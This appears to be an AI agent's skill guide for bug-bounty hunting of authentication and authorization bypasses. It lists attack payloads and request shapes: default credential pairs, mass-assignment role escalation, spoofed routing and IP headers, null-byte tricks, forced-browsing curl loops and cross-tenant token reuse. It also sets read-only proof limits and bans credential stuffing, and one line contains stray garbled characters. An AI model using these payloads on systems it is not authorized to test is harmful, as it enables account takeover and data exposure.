---
name: hunt-auth-bypass
description: Authentication & authorization bypass — hardcoded creds, logic flaws, default passwords, role confusion, header injection, magic endpoints, IDOR-adjacent authz. The umbrella skill for "I could get in when I shouldn't". Pairs with hunt-idor, hunt-otp, credential-attack.
---

# AUTH BYPASS — Advanced Guide

**Core:** Two different bugs share this name. (A) *Authentication* bypass: you become someone else / skip login entirely. (B) *Authorization* bypass: you're logged in as you, but reach another user's or an admin's data. Collect the target's whole auth flow first — every endpoint between "logged out" and "data returned" is a bypass candidate.

## 1. MAPPING THE AUTH SURFACE (do this before anything)

```bash
# Every auth decision point
curl -s "https://target.com/login" | grep -ioE "(action|href)=\"[^\"]*\"" | sort -u
# SSO/OAuth/SSO redirect targets
grep -r "redirect_uri\|response_type\|client_id" loginpage.html
# Alternate auth APIs often forgotten
for path in /api/login /api/auth /api/v2/login /auth/token /admin/login \
  /login.json /api/user/authenticate /j_spring_security_check; do
  curl -so /dev/null -w "%{http_code} $path\n" "https://target.com$path"
done
```

## 2. CREDENTIAL-LEVEL BYPASS

### Defaults & Hardcoded Identities
```bash
# Documentation, installation guides and public code often still contain seeded users
# Common live pairs seen in real bugs:
admin:admin, admin:password, admin:<company name>, test:test
root:root, system:password, guest:guest, <support@target>:<campaign-year>
```
- Also check: `admin` variants (`shopadmin`, `root@domain`), API docs "example" credentials reused in production, environment leak of seeded creds (`.env`卖了→ hunt-apikey-leak).

### Username / Email Enumeration responsive to auth behavior
```http
POST /login  email=real@x.com&pass=nope     → "password incorrect"
POST /login  email=fake@x.com&pass=nope     → "user not found"   (enumeration)
```
Also test: different response TIMES (hashing only when user exists), `?` reset-link behavior deltas.

## 3. LOGIC-LEVEL BYPASS (the big money)

### Response Status Manipulation / Client-side Gates
```javascript
// Server gives back 200 + user object with role:"customer"
// Client renders admin panel if role=="admin"
Intercept → role:"admin" → the SPA now shows admin routes (and the APIs below DO enforce nothing server-side?) 
// Confirm server impact: call admin API directly with your customer token.
```

### Parameter Pollution / Mass Assignment on Auth
```http
POST /register  email=me@x.com&pass=A&role=user
→ &role=admin   (mass assignment — welcome to admin role)
POST /api/login email=admin%00@victim.com (null byte / unicode / case tricks)
→ &email[]=victim@x.com  → &email=[victim@x.com]
```

### Magic / Forgotten Endpoints
```
/debug/auth, /test/auth, /staging — dev flows left live in production
/.well-known/* — discovery of account links
/install — unfinished setups with seeded or no-password admins
```

### Header Influenced Authorization
```http
X-Original-URL: /admin/delete-user
X-Rewrite-URL: /admin
X-HTTP-Method-Override: POST
Authorization: Bearer null        / Bearer undefined / Bearer none
X-Api-Key: <one of the "public" keys the mobile app or docs reveal>
```

### State Machines & the Zig-Jump
```
1. Start signup for VICTIM's email but abort before verification.
2. Login with VICTIM's email + YOUR chosen password if the flow allows re-register/claim.
3. The half-finished state wins over the real password (weighting bug).
```

### Token Flaws
```bash
# JWT/teams: see hunt-jwt for algorithm confusion, kid injection, public-key confusion
# Refresh token reuse across tenants: exchange YOUR token with a victim org id in body
POST /oauth/token grant_type=refresh_token&refresh_token=YOURRT&client_id=VICTIMS
```

## RUN THE AUTHORIZATION DIFFERENTIAL ON HTTPFLOW SESSIONS

The curl lines in §4 and §6 show request *shape*. The differential itself —
anonymous vs low-priv vs owner over the same endpoints — runs as named
`httpflow` sessions: an empty session for anonymous, one session per
controlled account (log in through httpflow's request flow, or `set_auth` /
`import_cookies` from a domain-filtered browser `get_cookies` capture).
That gives isolated cookie jars, repeatable exchanges and a structured
comparison, instead of hand-pasted `-b "session=..."` strings — credentials
transcribed through shell text, which drift out of sync with the browser and
mangle in transit. Browser-eval `fetch()` is the fallback when httpflow
cannot express the flow; record why in the ledger when you use it.

## 4. AUTHORIZATION ( logged-in-as-you reaching others' data )

```bash
# Systematic: with your own low-priv token, request every ID-bearing endpoint you can see
# with the IDs belonging to the ADMIN/other users
GET /api/admin/reports?user_id=2
GET /api/projects/<victim-uuid>/members
GET /api/user/2?fields[]=*                 (field inclusion bypasses row filters)
```
- "BOLA/IDOR" style — if your own ID is only different in ONE increment, linearize; if UUIDs, try name keys (`/user/victim`).
- Watch the *response shape*, not the status: `{"data":[]}` empty can still reveal existence (oracle) → indicates the ACL runs but you're below reporting threshold… confirm counts.

## 5. VERIFICATION REQUIREMENTS
1. The bypass must be reproducible end-to-end: show the response pairs (blocked vs bypassed).
2. "UI-only" claims are not enough — demo a *server* call that returns victim data without the second factor.
3. Enumeration claims need TWO accounts minimum: one real-existing but not yours, one fake.
4. Impact statement in plain language: what an attacker does next with this access, and what they cannot do — this keeps severity calibrated to program policy.

## 6. FORCED BROWSING — POST-LOGIN ENDPOINTS WITHOUT THE LOGIN

The route exists; only the nav hides it. Enumerate what an authenticated user CAN reach, then replay it unauthenticated and as a lower role:

```bash
# Harvest routes from the logged-in app: JS bundles, sitemap, robots, API spec
grep -oE '"/(admin|internal|manage|staff|api)[^"]*"' app.js | sort -u
# Replay each three ways and diff the responses
curl -s -o /dev/null -w "%{http_code}\n" "https://target.com/admin/users"            # no session
curl -s -b "session=<LOWPRIV>" "https://target.com/admin/users"                     # low-priv session
curl -s -b "session=<LOWPRIV>" -H "X-Forwarded-For: 127.0.0.1" "https://target.com/admin/users"  # IP-allowlist trust
```
Replay the three ways through the httpflow sessions from the block above —
the structured three-way diff is the deliverable, not terminal scrollback.
- Direct object URLs from emails/docs: password-gated share links, `/invoice/<id>`, export/download endpoints that check "logged in" but never "owner".
- Verb/path variants: GET blocked → try POST, trailing slash, `.json` suffix, `/api/v1` vs `/api/v2` (old version kept the weak check).
- Detection signal: 200 with real data where the UI flow returns 401/403. Trap: SPA shells return 200 + HTML for EVERY route — check the API response body, not the shell status.

**Attempt guarantee — the unlinked page.** Harvested routes only
cover pages someone linked. Every hunt also probes the conventional
unlinked set for the fingerprinted stack, unauthenticated and as the
low-priv actor: `/admin`, `/internal`, `/manage`, `/staff`,
`/console`, `/debug`, `/actuator`, `/metrics`, `/backup`, `/export`,
plus the product's own documented admin paths. Each probed path is a
ledger row with its status; a hunt that never requested an unlinked
admin path records forced browsing as UNTESTED, not as clean.

## 7. PARAMETER TAMPERING — ROLE FLAGS THE SERVER TRUSTS

```http
# Registration / profile update / invite accept — add or flip every privilege-shaped field
POST /api/profile   {"name":"me","isAdmin":true}
POST /api/register  {"email":"me@x.com","role":"admin","account_type":"staff","verified":true}
POST /api/invite/accept  {"team_id":1,"role":"owner"}
PATCH /api/users/me {"permissions":["*"],"plan":"enterprise","email_verified":true}
```
- Field-name sweep: `role, roles, isAdmin, is_admin, admin, user_type, account_type, level, group, scope, permissions, flags, verified, status`. Send one at a time; watch the RESPONSE object — servers often echo the accepted field before any effect is visible.
- Nested forms count too: `user[role]=admin`, JSON nested under `profile.settings`.
- Registration is the highest-value surface: a flag accepted at signup is pre-auth privilege escalation, no victim needed.
- Trap: the field is stored but never honoured (display-only). Proof requires the flag to UNLOCK something — see §10.

## 8. RESPONSE MANIPULATION (concept)

Old-school but still live in mobile/SPA flows: the server returns a failure object and the CLIENT decides the outcome.
```http
{"success":false,"otp_verified":false,"step":"blocked"}  →  edit to true/complete, client proceeds
```
- Only a bug if a later SERVER call accepts the resulting state (session upgraded, step marked done). Client proceeding to a screen whose APIs all 403 = not a finding.
- Watch for: step counters, `mfa_passed`, `age_verified`, `payment_status` echoed back by the client on the NEXT request and trusted.

## 9. RESET TOKENS, SESSION FIXATION, CROSS-REFS

- **Password-reset token flaws** (full depth in hunt-account-recovery / hunt-otp): token not bound to the account, token in Referer/leaked to third parties, host-header injection poisoning the reset LINK, token reusable / no expiry, response returns the token directly. Here just confirm: request a reset for YOUR second account and try the token against the FIRST.
- **Session fixation:** capture the pre-login session id the server hands you, log in, check the id did NOT rotate. Then the attack shape: set that id on a victim (subdomain cookie scope, `?sessionid=` accepted) → victim logs in → your fixed id is now authenticated. Rotation on login AND on privilege change is the fix; no rotation at login alone is the reportable flaw.
- **JWT flaws** → hunt-jwt (alg confusion, kid, weak secret). **OAuth/OIDC flaws** → hunt-oauth (redirect_uri, state, token leakage). **SAML** → hunt-saml-sso. One line each here; depth lives there.

## CREDENTIAL STUFFING — OUT OF METHODOLOGY

Do NOT run credential stuffing, password spraying at scale, or breached-cred replay. It targets real users' accounts, most programs ban it outright, and it is not needed: ONE default-credential check on documented pairs (§2) and lockout-behaviour observation prove the control gap without touching a credential list. If a program explicitly scopes a stuffing-resilience test, that is a separate written engagement — never improvise it inside a bounty hunt.

## 10. PROOF DISCIPLINE

```
- Gold standard: as the LOW-PRIV (or unauthenticated) actor, execute ONE
  admin-only function READ-ONLY (list users, view a config, fetch a report)
  and capture it. Read-only = no state changed, no user harmed, full proof.
- Never delete/modify real data to prove write access — the read that the
  role forbids already proves the ACL is missing; state write impact as
  inferred, or write only to YOUR OWN second account's objects.
- Pair every proof: same request WITH the low-priv token (works) and note
  what the correct behaviour is (403) — plus the admin-token baseline if
  you have a sanctioned admin test account.
```

## FALSE-POSITIVE TRAPS
```
- 200 + SPA shell on an admin route, APIs behind it all 403 = NOT a bypass.
- Role flag stored and echoed but honoured nowhere = hardening note, not a vuln.
- Forced-browse hit returns only YOUR OWN data (session-scoped) = works as designed.
- "Bypass" that needs the victim's token/cookie anyway = no boundary crossed.
- Staging/dev endpoint on an out-of-scope host = scope violation, not a finding.
```

## REPORTING CHECKLIST
```
[ ] Classified: authentication bypass vs authorization bypass
[ ] Blocked-vs-bypassed request/response pair, same endpoint
[ ] Actor stated exactly (unauthenticated / low-priv role / other tenant)
[ ] One read-only privileged action executed as proof — nothing altered
[ ] Reset/session/JWT/OAuth angle checked or cross-referenced
[ ] Impact bounded honestly: what this access does NOT grant, stated
[ ] No credential stuffing, no real-user data touched
```
